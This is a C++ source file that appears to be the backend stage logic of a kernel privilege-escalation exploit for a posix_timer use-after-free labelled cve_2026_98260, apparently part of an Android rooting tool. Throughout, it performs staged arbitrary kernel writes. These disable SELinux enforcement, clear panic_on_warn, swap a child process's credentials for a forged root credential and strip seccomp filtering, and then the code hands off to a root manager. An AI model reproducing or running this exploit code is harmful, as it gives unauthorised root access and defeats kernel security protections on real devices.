/*
 * LSPrivilege — cve_2026_98260 backend procedure.
 *
 * W1 disables SELinux with the byte-fix write (selinux_state - 7), W1b makes
 * the self-parent erase producible, W2 points the child's task->cred at the
 * reclaimed fake credential, and W3 clears the seccomp filter when one exists.
 * The handoff (cmd byte 'G') stays in the root_child frontend.
 */

#include "session/backend/cve_2026_98260_backend.hpp"

#include "session/backend/retry_stage.hpp"

#include "attack/ops.hpp"
#include "common.h"
#include "kernel/runtime_struct_offsets.h"
#include "kernel/target.h"
#include "kernel/target_constants.hpp"
#include "profile/accessors.hpp"
#include "route/posix_timer_core.h"
#include "route/posix_timer_route.h"
#include "route/route_policy.hpp"
#include "session/handoff_probe.hpp"
#include "session/manager_handoff.hpp"
#include "session/runtime_config.h"
#include "session/victim_process.hpp"
#include "support/fatal_error.hpp"
#include "support/run_state.hpp"

#include <unistd.h>

#include <cstdint>
#include <cstdio>
#include <string>
#include <sys/stat.h>

namespace lsprivilege::session::backend {
    namespace {
        uint64_t image_address(uint64_t offset) noexcept {
            return static_cast<uint64_t>(kernel::KIMAGE_TEXT_BASE) + offset;
        }

        bool write_stage(const ExploitSession &session, uintptr_t target, int32_t mode,
                         const char *desc) {
            const memory::WriteRequest request =
                    memory::WriteRequest::make(target, static_cast<memory::WriteMode>(mode), 1);
            return Cve2026_98260Policy::template attack_write<route::PosixTimerPolicy>(
                    const_cast<ExploitSession &>(session), request, desc);
        }

        int read_panic_on_warn() {
            FILE *file = fopen("/proc/sys/kernel/panic_on_warn", "r");
            int value = -1;
            if (file) {
                if (fscanf(file, "%d", &value) != 1) value = -1;
                fclose(file);
            }
            return value;
        }

        StageResult w1(ExploitSession &session) {
            if (attack::check_selinux_off()) {
                pr_success("SELinux already permissive\n");
                return StageResult::Continue;
            }
            const uint64_t enforcing_image =
                    image_address(session.profile.values()->offsets.selinux_enforcing);
            /* The core reports the KASLR slide measured from the trace event;
             * the text/data mapping needs no physical translation. */
            const uint64_t enforcing_runtime = enforcing_image + ptimer_slide();
            /* The core stores eight zero bytes; aiming seven bytes before the
             * state keeps `initialized` (offset 1) intact. */
            const uintptr_t target = static_cast<uintptr_t>(enforcing_runtime - 7);
            const RetryPolicy policy{
                .attempts = session.profile.w1_attempts(),
                .settle_usec = session.profile.w1_settle_us(),
                .failure_reason = "write failed",
            };
            if (retry_stage(
                        policy, "W1: SELinux byte fix",
                        [&](uint32_t) {
                            return write_stage(
                                    session, target,
                                    static_cast<int32_t>(memory::WriteMode::Zero),
                                    "W1: SELinux");
                        },
                        [&] { return victim::verify_selinux_stage(nullptr); })) {
                return StageResult::Continue;
            }
            pr_warning("W1: SELinux byte fix failed\n");
            return StageResult::Failed;
        }

        StageResult w1b(ExploitSession &session) {
            const profile::RouteGeometry &geometry = session.profile.values()->geometry;
            if (!geometry.ptimer_panic_on_warn) return StageResult::Continue;
            const int32_t panic_on_warn = read_panic_on_warn();
            if (panic_on_warn <= 0) {
                pr_info("W1b: panic_on_warn=%d, no write\n", panic_on_warn);
                return StageResult::Continue;
            }
            const uint64_t target =
                    image_address(*geometry.ptimer_panic_on_warn) + ptimer_slide();
            const RetryPolicy policy{
                .attempts = 3,
                .failure_reason = "write failed",
            };
            if (retry_stage(
                        policy, "W1b: panic_on_warn zero",
                        [&](uint32_t) {
                            return write_stage(
                                    session, static_cast<uintptr_t>(target),
                                    static_cast<int32_t>(memory::WriteMode::Zero),
                                    "W1b: panic_on_warn");
                        },
                        [&] { return read_panic_on_warn() == 0; })) {
                pr_success("W1b: panic_on_warn cleared\n");
                return StageResult::Continue;
            }
            /* A self-parent erase takes RB_EMPTY_NODE; never continue blind. */
            pr_error("W1b: panic_on_warn still set; refusing W2\n");
            return StageResult::Failed;
        }

        StageResult w2(ExploitSession &session, VictimChain &chain, uint64_t &task_out) {
            struct ptimer_config config{};
            if (!route::posix_timer_build_config(session.profile, session.addresses,
                                                 &config)) {
                pr_error("W2: posix_timer geometry is incomplete\n");
                return StageResult::Failed;
            }
            pid_t child = -1;
            uint64_t task = 0, cred = 0;
            int32_t cmd_write = -1, uid_read = -1;
            config.slide = ptimer_slide();
            const std::optional<session::ManagerTarget> manager =
                    session::resolve_manager_target();
            const std::optional<std::string> handoff =
                    manager ? session::manager_late_load_command(*manager) : std::nullopt;
            if (!manager || !handoff) {
                pr_error("W2: root manager handoff is unavailable\n");
                return StageResult::Failed;
            }
            bool spawned = false;
            for (uint32_t attempt = 1; attempt <= 4 && !spawned; attempt++) {
                spawned = ptimer_spawn_child(&config, handoff->c_str(), &child, &task,
                                             &cred, &cmd_write, &uid_read) == 0;
                if (!spawned) pr_warning("W2: child spawn attempt %u/4 failed\n", attempt);
            }
            if (!spawned) {
                pr_error("W2: child spawn/leak failed\n");
                return StageResult::Failed;
            }
            victim::VictimContext &pipes = session.victim;
            pipes.cmd_write.reset(cmd_write);
            pipes.uid_read.reset(uid_read);
            pipes.set_child(child);
            chain.child_alive = 1;
            task_out = task;

            const uintptr_t target = static_cast<uintptr_t>(
                    task + profile::task_cred_off());
            victim::w2_stage_context context = {.pipes = pipes};
            const RetryPolicy policy{
                .attempts = session.profile.w2_attempts(),
                .settle_usec = session.profile.w2_settle_us(),
                .write_backoff_usec = session.profile.w2_settle_us(),
                .failure_reason = "write failed",
            };
            const bool rooted = retry_stage(
                    policy, "W2: fake cred",
                    [&](uint32_t) {
                        if (!write_stage(session, target,
                                         static_cast<int32_t>(
                                                 memory::WriteMode::Credential),
                                         "W2: fake cred")) {
                            return false;
                        }
                        /* rb_erase dirties uid/gid at cred+8 with the target;
                         * the standalone chain repairs it with one zero write. */
                        const uint64_t planted = ptimer_last_plant();
                        return !planted ||
                               write_stage(
                                       session,
                                       static_cast<uintptr_t>(planted + 8),
                                       static_cast<int32_t>(memory::WriteMode::Zero),
                                       "W2: fake uid");
                    },
                    [&] { return victim::verify_w2_stage(&context); });
            if (rooted) {
                chain.ever_rooted = 1;
                /* The reclaimed pages carry stale timerqueue nodes; a keeper
                 * process must hold them after this process exits. */
                if (ptimer_retain_pages() != 0) {
                    pr_warning("W2: page keeper failed to start\n");
                }
                return StageResult::Continue;
            }
            /* A planted page cannot be reaped; leave the child parked and let
             * the process end dirty. */
            pr_warning("W2: fake cred write did not verify; child left parked\n");
            return StageResult::Failed;
        }

        StageResult w3(ExploitSession &session, VictimChain &chain,
                       const uint64_t task) {
            if (!attack::process_has_seccomp()) {
                pr_success("no seccomp filter; skipping W3\n");
                chain.seccomp_ok = 1;
                return StageResult::Continue;
            }
            victim::w2_stage_context context = {.pipes = session.victim};
            const uintptr_t flags_target = static_cast<uintptr_t>(
                    task + kernel::TASK_THREAD_INFO_FLAGS_OFF);
            const uintptr_t mode_target = static_cast<uintptr_t>(
                    task + profile::task_seccomp_off());
            const RetryPolicy policy{
                .attempts = session.profile.w3_attempts(),
                .settle_usec = session.profile.w3_settle_us(),
                .failure_reason = "write failed",
            };
            if (retry_stage(
                        policy, "W3: TIF_SECCOMP",
                        [&](uint32_t) {
                            if (!write_stage(
                                        session, flags_target,
                                        static_cast<int32_t>(memory::WriteMode::Zero),
                                        "W3: TIF_SECCOMP")) {
                                return false;
                            }
                            usleep(session.profile.w3_settle_us());
                            return write_stage(
                                    session, mode_target,
                                    static_cast<int32_t>(memory::WriteMode::Zero),
                                    "W3: seccomp mode");
                        },
                        [&] { return victim::verify_seccomp_probe_stage(&context); })) {
                chain.seccomp_ok = 1;
                return StageResult::Continue;
            }
            pr_warning("W3: seccomp clear failed; late-load may stay blocked\n");
            return StageResult::Continue;
        }
    } // namespace

    StageResult Cve2026_98260Policy::run_setup(ExploitSession &session,
                                               const profile::kernel_offsets &decoded,
                                               const char *debug_dir,
                                               bool force_attack) {
        support::disable_rseq_for_thread();
        kernel::set_unbuffer();
        signal(SIGPIPE, SIG_IGN);
        kernel::set_limit();
        route::reserve_standard_io();
        if (config::runtime_config_snapshot().init() != 0) {
            pr_error("runtime configuration failed errno=%d\n", errno);
            throw FatalError{};
        }
        if (debug_dir && debug_dir[0])
            config::runtime_config_snapshot().debug_dir = debug_dir;
        if (!session.profile.loaded())
            attack::install_profile(decoded);
        if (!force_attack && ksu_root_owned()) {
            pr_warning("%s already has root; skipping exploit\n",
                       config::runtime_config_snapshot().is_apatch() ? "APatch" : "KernelSU");
            return StageResult::Done;
        }
        attack::apply_iomem_cache();
        support::log_startup_context();
        support::init_p0_profile();
        kernel::pin_to_core(static_cast<size_t>(config::runtime_config_snapshot().main_cpu));
        pr_info("main thread running on cpu=%d\n", sched_getcpu());
        attack::timer_reset();
        attack::timer_mark("exploit start");
        if (!route::posix_timer_geometry_valid(session.profile)) {
            pr_error("posix_timer_uaf geometry is incomplete\n");
            throw FatalError{};
        }
        struct ptimer_config config{};
        if (!route::posix_timer_build_config(session.profile, session.addresses,
                                             &config) ||
            ptimer_setup(&config) != 0) {
            pr_error("posix_timer setup failed\n");
            return StageResult::Failed;
        }
        pr_info("ptimer cfg site=%#llx static=%#llx alloc=%u/%u/%u task=%u "
                "root_user=%#llx user_ns=%#llx ucounts=%#llx groups=%#llx\n",
                static_cast<unsigned long long>(config.timer_site_low21),
                static_cast<unsigned long long>(config.timer_site_static),
                config.timer_alloc_size, config.cred_req_size,
                config.cred_alloc_size, config.task_alloc_size,
                static_cast<unsigned long long>(config.root_user_off),
                static_cast<unsigned long long>(config.init_user_ns_off),
                static_cast<unsigned long long>(config.init_ucounts_off),
                static_cast<unsigned long long>(config.init_groups_off));
        return StageResult::Continue;
    }

    template <class Middleware>
    Status Cve2026_98260Policy::attack_write(ExploitSession &session,
                                             const memory::WriteRequest &request,
                                             const char *desc) {
        (void)session;
        pr_info("=== %s === target=0x%016zx mode=%d\n", desc,
                request.target, static_cast<int32_t>(request.mode));
        /* The 98260 write lands through the timerqueue erase, so it accepts
         * kernel image addresses (text/data mapping) as well as the direct
         * map. Anything outside both windows is refused. */
        bool allowed = attack::in_direct_map(request.target) != 0;
        if (!allowed) {
            const uint64_t image_base =
                    static_cast<uint64_t>(kernel::KIMAGE_TEXT_BASE) + ptimer_slide();
            const uint64_t target = static_cast<uint64_t>(request.target);
            allowed = target >= image_base && target < image_base + 0x40000000ULL;
        }
        if (!allowed) {
            pr_warning("  target is outside the kernel image and direct map, not writing\n");
            return 0;
        }
        const route::RouteStatus status = Middleware::run(&request);
        if (status.code != route::ROUTE_OK) {
            pr_warning("  posix_timer route did not produce a write (code=%d)\n",
                       static_cast<int32_t>(status.code));
            return 0;
        }
        return 1;
    }

    template <class Middleware>
    StageResult Cve2026_98260Policy::run(ExploitSession &session,
                                         const profile::kernel_offsets &decoded,
                                         const char *debug_dir, bool force_attack,
                                         VictimChain &chain) {
        switch (run_setup(session, decoded, debug_dir, force_attack)) {
            case StageResult::Failed: return StageResult::Failed;
            case StageResult::Done: return StageResult::Done;
            case StageResult::Continue: break;
        }
        switch (w1(session)) {
            case StageResult::Failed: return StageResult::Failed;
            case StageResult::Done: return StageResult::Done;
            case StageResult::Continue: break;
        }
        switch (w1b(session)) {
            case StageResult::Failed: return StageResult::Failed;
            case StageResult::Done: return StageResult::Done;
            case StageResult::Continue: break;
        }
        uint64_t task = 0;
        switch (w2(session, chain, task)) {
            case StageResult::Failed: return StageResult::Failed;
            case StageResult::Done: return StageResult::Done;
            case StageResult::Continue: break;
        }
        switch (w3(session, chain, task)) {
            case StageResult::Failed: return StageResult::Failed;
            case StageResult::Done: return StageResult::Done;
            case StageResult::Continue: break;
        }
        return StageResult::Continue;
    }

    template Status Cve2026_98260Policy::attack_write<route::PosixTimerPolicy>(
            ExploitSession &, const memory::WriteRequest &, const char *);
    template StageResult Cve2026_98260Policy::run<route::PosixTimerPolicy>(
            ExploitSession &, const profile::kernel_offsets &, const char *, bool, VictimChain &);
} // namespace lsprivilege::session::backend
